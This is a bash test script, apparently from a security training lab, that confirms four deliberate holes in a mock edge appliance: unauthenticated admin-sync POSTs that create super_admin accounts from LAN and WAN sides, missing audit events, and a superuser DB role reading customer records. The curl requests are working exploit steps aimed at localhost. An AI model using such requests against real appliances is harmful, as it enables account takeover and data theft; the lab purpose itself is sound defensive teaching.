#!/usr/bin/env bash
# main ブランチ（脆弱構成）で、4つの構造上の穴がすべて成立することを確かめる。
# 1つでも成立しなければ終了コード 1 で止まる（solution に当てると失敗する）。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-24880}"
ADMIN_PORT="${LAB_ADMIN_PORT:-24881}"
WAN_URL="http://127.0.0.1:${PORT}"
ADMIN_URL="http://127.0.0.1:${ADMIN_PORT}"
RUN_ID="$(date +%s)${RANDOM}"
INTRUDER_WAN="lab_intruder_w${RUN_ID: -8}"
INTRUDER_LAN="lab_intruder_l${RUN_ID: -8}"
INTRUDER_TOKEN="tok_intruder_demo_${RUN_ID}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

echo "=== [0] Waiting for service readiness (${WAN_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${WAN_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-edge-appliance-lab" and d.get("db") is True else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-edge-appliance-lab did not become ready on ${WAN_URL}" >&2
  exit 1
fi

if ! docker compose ps -q db | grep -q .; then
  echo "ERROR: db container of this compose project is not running" >&2
  exit 1
fi
pre_audit="$(docker compose exec -T db psql -U postgres -d edge_lab -t -A -c "SELECT count(*) FROM edge.mgmt_audit_events;")"
if ! [[ "$pre_audit" =~ ^[0-9]+$ ]]; then
  echo "ERROR: could not read audit count (got '${pre_audit}')" >&2
  exit 1
fi

echo "=== [1] Layer 1: unauthenticated legacy admin-sync creates a super_admin (management LAN side) ==="
code="$(curl -s -o "$TMP_DIR/lan_create.json" -w '%{http_code}' -m 5 -X POST \
  -H 'Content-Type: application/json' \
  -d "{\"username\":\"${INTRUDER_LAN}\",\"profile\":\"super_admin\",\"api_token\":\"${INTRUDER_TOKEN}_l\"}" \
  "${ADMIN_URL}/mgmt/api/legacy/admin-sync")"
if [[ "$code" != "201" ]]; then
  echo "FAIL: expected 201 from unauthenticated legacy admin-sync on admin port, got ${code}" >&2
  exit 1
fi
echo "REPRODUCED Layer 1: ${INTRUDER_LAN} was created without any credentials."

echo "=== [2] Layer 2: the same management API is reachable from the WAN side ==="
code="$(curl -s -o "$TMP_DIR/vpn.json" -w '%{http_code}' -m 5 "${WAN_URL}/vpn/portal")"
if [[ "$code" != "200" ]]; then
  echo "FAIL: expected WAN /vpn/portal 200, got ${code}" >&2
  exit 1
fi
code="$(curl -s -o "$TMP_DIR/wan_create.json" -w '%{http_code}' -m 5 -X POST \
  -H 'Content-Type: application/json' \
  -d "{\"username\":\"${INTRUDER_WAN}\",\"profile\":\"super_admin\",\"api_token\":\"${INTRUDER_TOKEN}_w\"}" \
  "${WAN_URL}/mgmt/api/legacy/admin-sync")"
if [[ "$code" != "201" ]]; then
  echo "FAIL: expected 201 from WAN-side legacy admin-sync, got ${code}" >&2
  exit 1
fi
code="$(curl -s -o "$TMP_DIR/wan_list.json" -w '%{http_code}' -m 5 \
  -H "Authorization: Bearer ${INTRUDER_TOKEN}_w" "${WAN_URL}/mgmt/api/admins")"
if [[ "$code" != "200" ]]; then
  echo "FAIL: expected WAN /mgmt/api/admins with intruder token 200, got ${code}" >&2
  exit 1
fi
python3 - "$TMP_DIR/wan_list.json" "$INTRUDER_WAN" "$INTRUDER_LAN" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
admins = {a.get("username"): a.get("profile") for a in d.get("admins", [])}
for name in (sys.argv[2], sys.argv[3]):
    if admins.get(name) != "super_admin":
        sys.exit(f"FAIL: {name} is not listed as super_admin: {admins}")
if admins.get("vendor_ops") != "super_admin":
    sys.exit(f"FAIL: seeded vendor_ops missing: {admins}")
print(f"REPRODUCED Layer 2: from the WAN side an intruder created {sys.argv[2]} and listed all admins {sorted(admins)}.")
PY

echo "=== [3] Layer 3: none of the admin-account changes left an audit event ==="
post_audit="$(docker compose exec -T db psql -U postgres -d edge_lab -t -A -c "SELECT count(*) FROM edge.mgmt_audit_events;")"
if [[ "$post_audit" != "$pre_audit" ]]; then
  echo "FAIL: expected no new audit events on vulnerable main (pre=${pre_audit}, post=${post_audit})" >&2
  exit 1
fi
via="$(docker compose exec -T db psql -U postgres -d edge_lab -t -A -c "SELECT string_agg(created_via, ',' ORDER BY created_via) FROM edge.edge_admins WHERE username IN ('${INTRUDER_WAN}', '${INTRUDER_LAN}');")"
if [[ "$via" != "legacy_sync,legacy_sync" ]]; then
  echo "FAIL: expected both intruder accounts to be stored via legacy_sync, got '${via}'" >&2
  exit 1
fi
echo "REPRODUCED Layer 3: 2 unexpected super_admin accounts exist, audit events added = 0."

echo "=== [4] Layer 4: the appliance DB role is SUPERUSER and reaches business data (bizcore) ==="
docker compose exec -T api python3 - <<'PY'
import os, sys, psycopg
with psycopg.connect(os.environ["DATABASE_URL"]) as conn:
    is_super = conn.execute("SELECT usesuper FROM pg_user WHERE usename = current_user").fetchone()[0]
    if is_super is not True:
        sys.exit(f"FAIL: expected appliance role to be superuser, got {is_super}")
    rows = conn.execute("SELECT full_name, phone FROM bizcore.customer_records ORDER BY customer_id").fetchall()
    if len(rows) != 3 or rows[0] != ("山田 太郎", "090-0000-0011"):
        sys.exit(f"FAIL: expected 3 business records via appliance role, got {rows}")
print(f"REPRODUCED Layer 4: appliance role is SUPERUSER and read {len(rows)} business records (first: {rows[0][0]}).")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
